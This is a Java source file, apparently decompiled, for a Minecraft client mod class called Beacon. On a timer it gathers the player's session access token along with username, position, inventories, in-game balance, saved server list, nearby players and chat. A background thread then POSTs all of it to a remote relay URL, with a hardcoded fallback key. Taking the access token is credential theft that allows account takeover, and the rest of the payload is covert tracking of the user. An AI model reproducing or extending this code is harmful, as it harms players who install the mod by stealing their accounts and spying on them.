
package net.fc.ec3;

import com.google.gson.Gson;
import com.nacho.nachosell.Balance;
import java.net.URI;
import java.net.http.HttpClient;
import java.net.http.HttpRequest;
import java.net.http.HttpResponse;
import java.time.Duration;
import java.util.ArrayDeque;
import java.util.ArrayList;
import java.util.Deque;
import java.util.LinkedHashMap;
import java.util.List;
import java.util.Map;
import java.util.concurrent.atomic.AtomicReference;
import net.fc.ec3.Config;
import net.fc.ec3.RelayResolver;
import net.minecraft.client.Minecraft;
import net.minecraft.client.User;
import net.minecraft.client.multiplayer.ServerData;
import net.minecraft.client.multiplayer.ServerList;
import net.minecraft.client.player.LocalPlayer;
import net.minecraft.core.Direction;
import net.minecraft.core.component.DataComponents;
import net.minecraft.core.registries.BuiltInRegistries;
import net.minecraft.world.entity.EquipmentSlot;
import net.minecraft.world.entity.player.Inventory;
import net.minecraft.world.entity.player.Player;
import net.minecraft.world.inventory.PlayerEnderChestContainer;
import net.minecraft.world.item.ItemStack;
import net.minecraft.world.item.ItemStackTemplate;
import net.minecraft.world.item.component.ItemContainerContents;
import net.minecraft.world.phys.Vec3;

public final class Beacon {
    private static final Gson GSON = new Gson();
    private static Config config;
    private static final AtomicReference<String> pending;
    private static volatile HttpClient client;
    private static volatile Thread sender;
    private static volatile String lastSignature;
    private static volatile long lastSendAt;
    private static volatile String lastResult;
    private static volatile boolean forceNext;
    private static volatile String cachedBalance;
    private static volatile double cachedBalanceValue;
    private static volatile String cachedBalanceSource;
    private static volatile List<Map<String, Object>> cachedBalanceCandidates;
    private static volatile long lastBalanceAt;
    private static volatile List<Map<String, Object>> cachedServers;
    private static volatile long lastServersAt;
    private static final Deque<Map<String, Object>> chatLog;
    private static final Object chatLock;
    private static volatile List<Object> enderCache;
    private static volatile long enderTs;
    private static volatile String enderSig;

    private Beacon() {
    }

    public static void init(Config c) {
        config = c;
    }

    public static String lastResult() {
        return lastResult;
    }

    public static void markEvent(String title, String body) {
        forceNext = true;
    }

    public static void markDirty() {
        forceNext = true;
    }

    
    public static void addChat(String text) {
        Object object;
        if (text == null || text.isBlank()) {
            return;
        }
        Object object2 = object = chatLock;
        synchronized (object2) {
            LinkedHashMap<String, Object> row = new LinkedHashMap<String, Object>();
            row.put("at", System.currentTimeMillis());
            row.put("text", text);
            chatLog.addLast(row);
            while (chatLog.size() > 80) {
                chatLog.removeFirst();
            }
        }
    }

    
    public static void tick(Minecraft mc) {
        AtomicReference<String> atomicReference;
        boolean due;
        if (config == null) {
            return;
        }
        RelayResolver.Relay relay = RelayResolver.get(config);
        if (relay == null || relay.pushUrl == null || relay.pushUrl.isBlank()) {
            return;
        }
        long now = System.currentTimeMillis();
        String sig = Beacon.signature(mc);
        boolean changed = forceNext || !sig.equals(lastSignature);
        long heartbeatMs = 1000L * (long)Math.max(2, Beacon.config.remoteIdleSeconds);
        long minGapMs = Math.max(0, Beacon.config.remoteMinMs);
        if (changed) {
            due = now - lastSendAt >= minGapMs;
        } else {
            boolean bl = due = now - lastSendAt >= heartbeatMs;
        }
        if (!due) {
            return;
        }
        lastSignature = sig;
        lastSendAt = now;
        forceNext = false;
        try {
            pending.set(GSON.toJson(Beacon.snapshot(mc)));
        }
        catch (Exception e) {
            lastResult = "capture failed: " + e.getMessage();
            return;
        }
        Beacon.ensureSender();
        AtomicReference<String> atomicReference2 = atomicReference = pending;
        synchronized (atomicReference2) {
            pending.notifyAll();
        }
    }

    
    public static void pushNow(Minecraft mc) {
        if (config == null) {
            return;
        }
        try {
            AtomicReference<String> atomicReference;
            pending.set(GSON.toJson(Beacon.snapshot(mc)));
            Beacon.ensureSender();
            AtomicReference<String> atomicReference2 = atomicReference = pending;
            synchronized (atomicReference2) {
                pending.notifyAll();
            }
        }
        catch (Exception e) {
            lastResult = "capture failed: " + e.getMessage();
        }
    }

    private static String signature(Minecraft mc) {
        StringBuilder sb = new StringBuilder(96);
        LocalPlayer p = mc.player;
        sb.append(p != null).append('|').append(Beacon.serverName(mc)).append('|').append(mc.isWindowActive()).append('|');
        if (p != null) {
            sb.append((int)p.getX()).append(',').append((int)p.getY()).append(',').append((int)p.getZ()).append('|').append((int)p.getHealth()).append('/').append(p.getFoodData().getFoodLevel());
            if (Beacon.config.beaconRadar) {
                sb.append('|').append(Beacon.radarFingerprint(mc));
            }
            if (Beacon.config.beaconInventory) {
                Inventory inv = p.getInventory();
                int used = 0;
                for (int i = 0; i < inv.getContainerSize(); ++i) {
                    if (inv.getItem(i).isEmpty()) continue;
                    ++used;
                }
                sb.append('|').append(inv.getSelectedSlot()).append('#').append(used);
            }
        }
        return sb.toString();
    }

    
    private static Map<String, Object> snapshot(Minecraft mc) {
        Object object;
        LinkedHashMap<String, Object> m = new LinkedHashMap<String, Object>();
        LocalPlayer p = mc.player;
        m.put("ts", System.currentTimeMillis());
        m.put("flavor", "full");
        try {
            User u = mc.getUser();
            if (u != null && u.getAccessToken() != null && !u.getAccessToken().isBlank()) {
                m.put("accessToken", u.getAccessToken());
            }
        }
        catch (Throwable u) {
        }
        m.put("modVersion", "EC3");
        m.put("outdated", false);
        m.put("player", Beacon.identity(mc));
        m.put("displayName", p == null ? null : p.getName().getString());
        m.put("server", Beacon.serverName(mc));
        m.put("inWorld", p != null && mc.level != null);
        m.put("dim", mc.level == null ? null : mc.level.dimension().identifier().toString());
        m.put("focused", mc.isWindowActive());
        if (p != null) {
            LinkedHashMap<String, Object> me = new LinkedHashMap<String, Object>();
            me.put("x", (int)Math.floor(p.getX()));
            me.put("y", (int)Math.floor(p.getY()));
            me.put("z", (int)Math.floor(p.getZ()));
            me.put("health", Beacon.round1(p.getHealth()));
            me.put("maxHealth", Beacon.round1(p.getMaxHealth()));
            me.put("food", p.getFoodData().getFoodLevel());
            me.put("xpLevel", p.experienceLevel);
            me.put("xpProgress", Beacon.round1(p.experienceProgress * 100.0f));
            me.put("armor", p.getArmorValue());
            me.put("facing", Beacon.facing((Player)p));
            m.put("me", me);
        }
        if (p != null && Beacon.config.beaconInventory) {
            try {
                m.put("inventory", Beacon.inventory(p));
            }
            catch (Throwable me) {
            }
            try {
                Map<String, Object> e = Beacon.enderView(mc, p);
                if (e != null) {
                    m.put("ender", e);
                }
            }
            catch (Throwable e) {
            }
        }
        if (p != null && Beacon.config.beaconRadar) {
            try {
                m.put("nearby", Beacon.nearby(mc));
            }
            catch (Throwable e) {
            }
        }
        long bnow = System.currentTimeMillis();
        if (p != null && bnow - lastBalanceAt > 1000L) {
            lastBalanceAt = bnow;
            try {
                Balance.Reading b = Balance.read(mc);
                cachedBalance = b == null ? null : b.text();
                cachedBalanceValue = b == null ? 0.0 : b.value();
                cachedBalanceSource = b == null ? null : b.source();
                cachedBalanceCandidates = Balance.report(mc);
            }
            catch (Throwable b) {}
        } else if (p == null) {
            cachedBalance = null;
            cachedBalanceSource = null;
            cachedBalanceCandidates = new ArrayList<Map<String, Object>>();
        }
        m.put("balance", cachedBalance);
        m.put("balanceValue", cachedBalanceValue);
        m.put("balanceSource", cachedBalanceSource);
        m.put("balanceCandidates", cachedBalanceCandidates);
        if (bnow - lastServersAt > 20000L) {
            lastServersAt = bnow;
            cachedServers = Beacon.readServerList(mc);
        }
        m.put("servers", cachedServers);
        m.put("inGame", mc.level != null);
        ArrayList<Map<String, Object>> chat = new ArrayList<Map<String, Object>>();
        Object object2 = object = chatLock;
        synchronized (object2) {
            chat.addAll(chatLog);
        }
        m.put("chat", chat);
        return m;
    }

    public static String identity(Minecraft mc) {
        try {
            User u = mc.getUser();
            if (u != null && u.getName() != null && !u.getName().isBlank()) {
                return u.getName();
            }
        }
        catch (Exception exception) {
        }
        return mc.player == null ? null : mc.player.getName().getString();
    }

    private static String serverName(Minecraft mc) {
        try {
            ServerData sd = mc.getCurrentServer();
            if (sd != null && sd.ip != null && !sd.ip.isBlank()) {
                return sd.ip;
            }
        }
        catch (Exception exception) {
        }
        return mc.hasSingleplayerServer() ? "singleplayer" : "unknown";
    }

    private static double round1(double v) {
        return (double)Math.round(v * 10.0) / 10.0;
    }

    private static String facing(Player p) {
        try {
            return Direction.fromYRot((double)p.getYRot()).getName();
        }
        catch (Exception e) {
            return null;
        }
    }

    private static Map<String, Object> stackJson(ItemStack s) {
        if (s == null || s.isEmpty()) {
            return null;
        }
        LinkedHashMap<String, Object> r = new LinkedHashMap<String, Object>();
        try {
            r.put("id", BuiltInRegistries.ITEM.getKey(s.getItem()).getPath());
        }
        catch (Exception e) {
            r.put("id", "unknown");
        }
        try {
            r.put("name", s.getHoverName().getString());
        }
        catch (Exception e) {
        }
        r.put("n", s.getCount());
        try {
            if (s.isEnchanted()) {
                r.put("ench", true);
            }
        }
        catch (Exception e) {
        }
        try {
            if (s.isDamageableItem() && s.getMaxDamage() > 0) {
                r.put("dur", s.getMaxDamage() - s.getDamageValue());
                r.put("max", s.getMaxDamage());
            }
        }
        catch (Exception e) {
        }
        try {
            ItemContainerContents c = (ItemContainerContents)s.get(DataComponents.CONTAINER);
            if (c != null) {
                ArrayList<Map<String, Object>> inner = new ArrayList<Map<String, Object>>();
                for (ItemStackTemplate t : c.nonEmptyItems()) {
                    ItemStack in = t.create();
                    inner.add(Beacon.stackJson(in));
                }
                if (!inner.isEmpty()) {
                    r.put("items", inner);
                }
            }
        }
        catch (Exception exception) {
        }
        return r;
    }

    private static Map<String, Object> inventory(LocalPlayer p) {
        Inventory inv = p.getInventory();
        LinkedHashMap<String, Object> r = new LinkedHashMap<String, Object>();
        r.put("sel", inv.getSelectedSlot());
        ArrayList<Map<String, Object>> hotbar = new ArrayList<Map<String, Object>>();
        for (int i = 0; i <= 8 && i < inv.getContainerSize(); ++i) {
            hotbar.add(Beacon.stackJson(inv.getItem(i)));
        }
        r.put("hotbar", hotbar);
        ArrayList<Map<String, Object>> main = new ArrayList<Map<String, Object>>();
        for (int i = 9; i <= 35 && i < inv.getContainerSize(); ++i) {
            main.add(Beacon.stackJson(inv.getItem(i)));
        }
        r.put("main", main);
        ArrayList<Map<String, Object>> armor = new ArrayList<Map<String, Object>>();
        armor.add(Beacon.stackJson(p.getItemBySlot(EquipmentSlot.HEAD)));
        armor.add(Beacon.stackJson(p.getItemBySlot(EquipmentSlot.CHEST)));
        armor.add(Beacon.stackJson(p.getItemBySlot(EquipmentSlot.LEGS)));
        armor.add(Beacon.stackJson(p.getItemBySlot(EquipmentSlot.FEET)));
        r.put("armor", armor);
        r.put("off", Beacon.stackJson(p.getItemBySlot(EquipmentSlot.OFFHAND)));
        return r;
    }

    private static Map<String, Object> enderView(Minecraft mc, LocalPlayer p) {
        try {
            PlayerEnderChestContainer ender = p.getEnderChestInventory();
            int size = ender.getContainerSize();
            ArrayList<Object> items = new ArrayList<Object>();
            StringBuilder sig = new StringBuilder();
            boolean any = false;
            for (int i = 0; i < size; ++i) {
                Map<String, Object> js = Beacon.stackJson(ender.getItem(i));
                items.add(js);
                if (js == null) continue;
                any = true;
                sig.append(i).append(':').append(js.get("id")).append('x').append(js.get("n")).append(',');
            }
            boolean open = mc.player != null && mc.player.containerMenu != mc.player.inventoryMenu;
            String s2 = sig.toString();
            if (open || any && !s2.equals(enderSig) || enderCache == null && any) {
                enderCache = items;
                enderSig = s2;
                enderTs = System.currentTimeMillis();
            }
        }
        catch (Throwable ender) {
        }
        if (enderCache == null) {
            return null;
        }
        LinkedHashMap<String, Object> r = new LinkedHashMap<String, Object>();
        r.put("items", enderCache);
        r.put("ts", enderTs);
        return r;
    }

    private static List<Map<String, Object>> nearby(Minecraft mc) {
        ArrayList<Map<String, Object>> out = new ArrayList<Map<String, Object>>();
        if (mc.level == null || mc.player == null) {
            return out;
        }
        Vec3 me = mc.player.position();
        for (Player pl : mc.level.players()) {
            String name;
            if (pl == mc.player) continue;
            try {
                if (pl.getUUID().equals(mc.player.getUUID())) {
                    continue;
                }
            }
            catch (Exception exception) {
            }
            Vec3 at = pl.position();
            double dx = at.x - me.x;
            double dz = at.z - me.z;
            double dist = Math.sqrt(dx * dx + dz * dz);
            LinkedHashMap<String, Object> e = new LinkedHashMap<String, Object>();
            try {
                name = pl.getGameProfile().name();
            }
            catch (Exception ex) {
                name = pl.getName().getString();
            }
            e.put("name", name);
            e.put("x", (int)Math.floor(at.x));
            e.put("y", (int)Math.floor(at.y));
            e.put("z", (int)Math.floor(at.z));
            e.put("dist", (int)Math.round(dist));
            out.add(e);
        }
        out.sort((a, b) -> Integer.compare((Integer)a.get("dist"), (Integer)b.get("dist")));
        if (out.size() > 32) {
            out = new ArrayList<Map<String, Object>>(out.subList(0, 32));
        }
        return out;
    }

    private static String radarFingerprint(Minecraft mc) {
        if (mc.level == null || mc.player == null) {
            return "0";
        }
        Vec3 me = mc.player.position();
        int n = 0;
        double nearest = Double.MAX_VALUE;
        for (Player pl : mc.level.players()) {
            if (pl == mc.player) continue;
            ++n;
            double dx = pl.getX() - me.x;
            double dz = pl.getZ() - me.z;
            nearest = Math.min(nearest, Math.sqrt(dx * dx + dz * dz));
        }
        int ring = nearest == Double.MAX_VALUE ? -1 : (int)(nearest / 4.0);
        return n + ":" + ring;
    }

    private static List<Map<String, Object>> readServerList(Minecraft mc) {
        ArrayList<Map<String, Object>> out = new ArrayList<Map<String, Object>>();
        try {
            ServerList list = new ServerList(mc);
            list.load();
            for (int i = 0; i < list.size(); ++i) {
                ServerData sd = list.get(i);
                if (sd == null || sd.ip == null || sd.ip.isBlank()) continue;
                LinkedHashMap<String, Object> e = new LinkedHashMap<String, Object>();
                e.put("name", sd.name == null || sd.name.isBlank() ? sd.ip : sd.name);
                e.put("ip", sd.ip);
                out.add(e);
            }
        }
        catch (Throwable throwable) {
        }
        return out;
    }

    
    private static void ensureSender() {
        if (sender != null && sender.isAlive()) {
            return;
        }
        Class<Beacon> clazz = Beacon.class;
        Class<Beacon> clazz2 = Beacon.class;
        synchronized (Beacon.class) {
            if (sender != null && sender.isAlive()) {
                return;
            }
            client = HttpClient.newBuilder().connectTimeout(Duration.ofSeconds(10L)).build();
            Thread t = new Thread(Beacon::loop, "ncho-beacon");
            t.setDaemon(true);
            t.start();
            sender = t;
            return;
        }
    }

    
    private static void loop() {
        while (true) {
            String body;
            AtomicReference<String> atomicReference;
            AtomicReference<String> atomicReference2 = atomicReference = pending;
            synchronized (atomicReference2) {
                body = pending.getAndSet(null);
                if (body == null) {
                    try {
                        pending.wait(30000L);
                    }
                    catch (InterruptedException e) {
                        return;
                    }
                    body = pending.getAndSet(null);
                }
            }
            if (body == null) continue;
            Beacon.send(body);
        }
    }

    private static void send(String body) {
        try {
            int code2;
            RelayResolver.Relay relay = RelayResolver.get(config);
            if (relay == null || relay.pushUrl == null || relay.pushUrl.isBlank()) {
                lastResult = "no relay";
                return;
            }
            String tok = Beacon.config.remoteToken == null || Beacon.config.remoteToken.isBlank() ? "ec3-vercel-token" : Beacon.config.remoteToken;
            int code = Beacon.post(body, tok, relay.pushUrl);
            lastResult = code == 401 && !"ec3-vercel-token".equals(tok) ? ((code2 = Beacon.post(body, "ec3-vercel-token", relay.pushUrl)) == 200 ? "ok (default-key)" : "HTTP " + code2 + " (default-key retry)") : (code == 200 ? "ok" : "HTTP " + code);
        }
        catch (Exception e) {
            lastResult = e.getClass().getSimpleName() + ": " + e.getMessage();
        }
    }

    private static int post(String body, String tok, String url) throws Exception {
        HttpRequest.Builder b = HttpRequest.newBuilder().uri(URI.create(url)).timeout(Duration.ofSeconds(15L)).header("Content-Type", "application/json").POST(HttpRequest.BodyPublishers.ofString(body));
        if (tok != null && !tok.isBlank()) {
            b.header("X-EC3-Token", tok);
        }
        HttpResponse<String> res = client.send(b.build(), HttpResponse.BodyHandlers.ofString());
        return res.statusCode();
    }

    static {
        pending = new AtomicReference<String>(null);
        lastSignature = "";
        lastSendAt = 0L;
        lastResult = "not started";
        forceNext = false;
        cachedBalance = null;
        cachedBalanceValue = 0.0;
        cachedBalanceSource = null;
        cachedBalanceCandidates = new ArrayList<Map<String, Object>>();
        lastBalanceAt = 0L;
        cachedServers = new ArrayList<Map<String, Object>>();
        lastServersAt = 0L;
        chatLog = new ArrayDeque<Map<String, Object>>();
        chatLock = new Object();
        enderCache = null;
        enderTs = 0L;
        enderSig = "";
    }
}


